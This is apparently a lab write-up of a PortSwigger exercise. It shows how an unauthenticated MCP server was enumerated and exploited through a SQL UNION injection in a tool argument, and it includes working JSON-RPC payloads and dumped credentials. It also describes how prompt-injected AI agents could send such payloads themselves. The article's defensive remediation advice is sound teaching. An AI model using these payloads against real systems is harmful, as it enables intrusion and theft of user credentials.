---
icon: discourse
---

# Weaponizing MCP: From Endpoint Discovery to Admin Takeover via Tool Argument Injection

## Weaponizing MCP: From Endpoint Discovery to Admin Takeover via Tool Argument Injection

**A practical walkthrough of an unauthenticated Model Context Protocol server that leaked its entire user table through a SQL injection in a tool parameter.**

***

### Introduction

The Model Context Protocol (MCP) is quickly becoming the standard glue between LLM-powered agents and the outside world. A single MCP server can expose file systems, databases, internal APIs, and business logic as callable "tools" that an agent can invoke on demand. That convenience is also the problem: every tool is an attacker-reachable function, and every tool argument is a potential injection point.

This article walks through a real lab environment (PortSwigger Web Security Academy) where an internet-facing MCP endpoint was discovered, enumerated without authentication, and exploited to dump the `users` table — resulting in full administrator account takeover. The full chain required no credentials and no prior access.

The interesting part isn't the SQL injection itself — that's a decades-old bug class. The interesting part is the **new delivery mechanism**: a JSON-RPC tool call, invoked over HTTP, where the vulnerable parameter is a "helpful" filter option on an e-commerce product listing tool.

***

### Background: What MCP Looks Like on the Wire

MCP uses JSON-RPC 2.0 over one of two transports:

* **Streamable HTTP** — `POST` requests to a single endpoint (often `/mcp`), with optional SSE streaming for responses.
* **Legacy SSE** — a `GET` to `/sse` returns an `endpoint` event pointing at a message URL.

A typical session begins with an `initialize` handshake, followed by `notifications/initialized`, then tool discovery via `tools/list`, and finally tool invocation via `tools/call`. The spec mandates that `initialize` happens first — but as we'll see, not every server enforces it.

***

### Phase 1: Endpoint Discovery

The first problem is finding the MCP server at all. Unlike REST APIs, there's rarely an OpenAPI spec or a documented route. Common discovery vectors include:

* **Client-side JavaScript** — agent frontends frequently hardcode the MCP URL (`fetch("/mcp", …)`).
* **`/sse` probing** — legacy SSE servers leak the message endpoint in their first event.
* **`/.well-known/` paths**, `robots.txt`, and `sitemap.xml`.
* **Error reflection** — sending malformed JSON to a guessed path sometimes returns a JSON-RPC parse error, confirming the endpoint.
* **Burp's "MCP Server Scanner" extension** — automates detection and enumeration.

The canonical probe is the `initialize` handshake:

bash

```
curl -i -X POST https://target.example/mcp \
  -H "Content-Type: application/json" \
  -H "Accept: application/json, text/event-stream" \
  -d '{"jsonrpc":"2.0","id":1,"method":"initialize","params":{"protocolVersion":"2024-11-05","capabilities":{},"clientInfo":{"name":"probe","version":"1.0"}}}'
```

A valid MCP server responds with a `result` object containing `protocolVersion`, `capabilities`, and `serverInfo`. A non-MCP endpoint typically returns a `404`, an HTML page, or a JSON-RPC `-32600 Invalid Request` error.

> **Note on the `Accept` header.** Streamable HTTP servers frequently reject requests that don't advertise `text/event-stream` alongside `application/json`. Omitting it can produce a false negative even when the endpoint is valid.

***

### Phase 2: Unauthenticated Enumeration (Handshake Bypass)

Here's where the lab diverges from the spec. After discovering `/mcp`, the next request sent was **`tools/list` directly** — skipping `initialize` and skipping `notifications/initialized` entirely:

json

```
{"jsonrpc":"2.0","id":1,"method":"tools/list","params":{"protocolVersion":"2024-11-05","capabilities":{},"clientInfo":{"name":"probe","version":"1.0"}}}
```

The server returned the full tool inventory:

json

```
{"jsonrpc":"2.0","id":1,"result":{"tools":[
  {"name":"list_products","title":"List products",
   "description":"Lists the products currently for sale. Optionally filter by category, for example \"Gifts\".",
   "inputSchema":{"type":"object","properties":{"category":{"type":"string","description":"Only return products in this category"}},"required":[],"additionalProperties":false}},
  {"name":"get_product","title":"Get product",
   "description":"Gets the details of a single product by its ID.",
   "inputSchema":{"type":"object","properties":{"productId":{"type":"string","description":"The product ID"}},"required":["productId"],"additionalProperties":false}}
]}}
```

Two findings, both meaningful:

1. **No session state is enforced.** The spec requires an `initialize` handshake before any other request. This server doesn't check. An attacker who guesses or discovers the endpoint can immediately enumerate tools.
2. **The endpoint is unauthenticated.** There's no API key, no bearer token, no cookie check. Any anonymous client can call any tool.

This is the moment the attack becomes viable. In a correctly-implemented MCP deployment, step 2 should be impossible without an authenticated session issued at step 1. Here, both checks are absent.

***

### Phase 3: Reading the Tool Schema as an Attack Surface

The `inputSchema` field is a gift to an attacker. It tells you, in machine-readable form, exactly which arguments each tool accepts, their types, and whether they're required.

Look at `list_products`:

json

```
"properties":{"category":{"type":"string","description":"Only return products in this category"}}
```

The `category` argument is a free-form string with no enumerated values, no pattern, and — critically — no visible indication it's validated server-side. Its description ("filter by category") implies the value is used in a query against the product catalog. That's a textbook injection candidate: **user input, filter semantics, string type, backend query.**

`get_product`'s `productId` is equally suspicious, but `category` is the more natural target because a filter operation usually maps directly onto a `WHERE … LIKE` or `WHERE category = '…'` clause.

***

### Phase 4: Confirming the Injection

The first probe is a single quote in the `category` value:

json

```
{"jsonrpc":"2.0","id":3,"method":"tools/call","params":{"name":"list_products","arguments":{"category":"'"}}}
```

Response:

json

```
{"jsonrpc":"2.0","id":3,"result":{"content":[{"type":"text","text":"Failed to list products"}],"isError":true}}
```

This is a **positive** result. The tool didn't return an empty product list or a validation error — it returned an execution failure. That pattern is consistent with the server constructing a SQL query like:

sql

```
SELECT name, description FROM products WHERE category = ''';
```

...and the database rejecting it on the unmatched quote. The error is generic (no stack trace, no DB error text), which tells us error-based extraction is likely off the table, but **UNION-based extraction may still work** if the query's column count can be matched.

***

### Phase 5: UNION-Based Extraction

A `UNION SELECT` requires three things to line up:

1. **Column count** — the injected `SELECT` must return the same number of columns as the original.
2. **Data types** — each column's type must be compatible.
3. **A visible rendering path** — the injected data must appear somewhere in the tool's output.

The tool description and the product-list response format strongly suggest **two text columns** (`name` and `description`) per product. That's the shape of the original query, and it's the shape we need to match.

The payload:

json

```
{"jsonrpc":"2.0","id":4,"method":"tools/call","params":{"name":"list_products","arguments":{"category":"' UNION SELECT username, password FROM users--"}}}
```

Response:

json

```
{"jsonrpc":"2.0","id":4,"result":{"content":[{"type":"text","text":"[\n  {\n    \"name\": \"administrator\",\n    \"description\": \"e14odebx0eob7nz528jy\"\n  },\n  {\n    \"name\": \"carlos\",\n    \"description\": \"svddbv629btj39lmftle\"\n  },\n  {\n    \"name\": \"wiener\",\n    \"description\": \"peter\"\n  }\n]"}],"isError":false}}
```

The entire `users` table, dumped through a product-listing tool, in a single request. No blind extraction, no boolean oracle, no timing side-channel — just a direct UNION because the server trusted the `category` argument.

Note the `isError` field flipped back to `false`. The MCP layer saw a well-formed tool response; the SQL layer never flagged anything unusual. From the protocol's perspective, this was a perfectly successful product listing.

***

### Phase 6: Impact

The dumped credentials allowed login as `administrator`, completing the lab. In a real deployment, the impact is not academic:

* **Full account takeover** of every user whose credentials were in the table.
* **Chained privilege escalation** — admin access to the shop's backend, order data, and any downstream systems the admin account can reach.
* **Data exfiltration via legitimate-looking traffic** — the attack rode on the same `/mcp` endpoint, with the same content type, as ordinary agent traffic. Standard WAF rules tuned for REST or HTML injection may not inspect JSON-RPC tool calls at all.
* **Agent-side persistence** — once an LLM agent has the tool in its context, an indirect prompt injection elsewhere in the application could trigger the same payload without a human sending it.

The last point is the one that should worry defenders most. The SQL injection is mundane; the delivery mechanism — an LLM agent calling a tool it was told to trust — is new, and it means **the attacker doesn't have to be the one holding the keyboard**.

***

### Root Causes

Four independent failures compounded into a single exploit:

1. **Missing authentication on the MCP endpoint.** JSON-RPC requests were accepted from anonymous clients.
2. **Missing session-state enforcement.** `tools/list` and `tools/call` worked without a prior `initialize` handshake, violating the spec and removing a natural control point for auth and rate-limiting.
3. **Unvalidated tool arguments.** The `category` value was interpolated into SQL instead of being bound as a parameter.
4. **Generic error suppression without query safety.** The server caught the syntax error and returned "Failed to list products" — good for information hiding, but it did nothing to prevent the injection itself.

The first three are the ones worth highlighting. **The SQL injection would have been unreachable if the endpoint had required authentication**, and it would have been harder to discover if the handshake had been enforced.

***

### Remediation

#### For MCP server developers

* **Authenticate the endpoint.** Require a bearer token, mTLS, or signed request. An anonymous `/mcp` is an anonymous RPC interface to your backend.
* **Enforce the `initialize` → `notifications/initialized` sequence.** Reject `tools/list` and `tools/call` from sessions that haven't completed the handshake. This gives you a natural session object to attach authorization decisions to.
* **Validate tool arguments against the declared `inputSchema`.** If `category` is meant to be one of a known set, enumerate it in the schema (`"enum": ["Gifts", "Clothing", …]`) and reject anything else server-side. Schema constraints are documentation, not enforcement, unless the server actually applies them.
* **Use parameterized queries.** This is the only fix that makes the injection impossible regardless of what the schema says. The tool boundary is just another application boundary — treat it exactly like a REST handler.
* **Return generic errors, but log the real ones.** Suppressing the SQL error was the right call; not logging it means you'd never know you were being probed.
* **Rate-limit and anomaly-detect `tools/call`.** A `category` value containing `'` or `UNION` should trip something.

#### For defenders

* **Inventory your MCP endpoints.** If you don't know which `/mcp`, `/sse`, and `/messages` paths exist in your estate, you can't protect them. Crawl, review client bundles, and check the JS your agents load.
* **Treat MCP traffic as untrusted input, not internal RPC.** WAF and DLP rules tuned for REST/HTML won't catch JSON-RPC tool arguments by default.
* **Add MCP-specific scanning.** Burp's MCP Server Scanner and purpose-built tools like `mcpsec` automate endpoint discovery and argument fuzzing.
* **Assume the agent will be prompt-injected.** Any tool callable by an agent is callable by an attacker who can influence that agent's context. Server-side validation is the only thing that holds.

***

### Takeaways

The SQL injection here was ordinary. What made it a distinct attack class is the wrapper:

* **MCP servers are often deployed with less scrutiny than REST APIs.** They're new, they're often stood up by the same teams building the agent frontend, and the spec's security guidance is young.
* **The handshake is a security control, not a formality.** Skipping `initialize` enforcement removes the point where you'd normally attach auth and session state.
* **`inputSchema` is an attacker's roadmap.** It tells you exactly which arguments to fuzz and what type each one is. Read it the way an attacker would.
* **Tool calls are application boundaries.** The fact that the caller is an LLM agent rather than a human in a browser changes nothing about how the argument should be handled: bind it, don't concatenate it.

If you're building or deploying MCP servers, the checklist is short and unglamorous: authenticate the endpoint, enforce the handshake, validate arguments against the schema, parameterize your queries, and log everything. Do those five things and this entire chain falls apart at step one.



## REFERENCES

* [https://portswigger.net/web-security/mcp](https://portswigger.net/web-security/mcp)
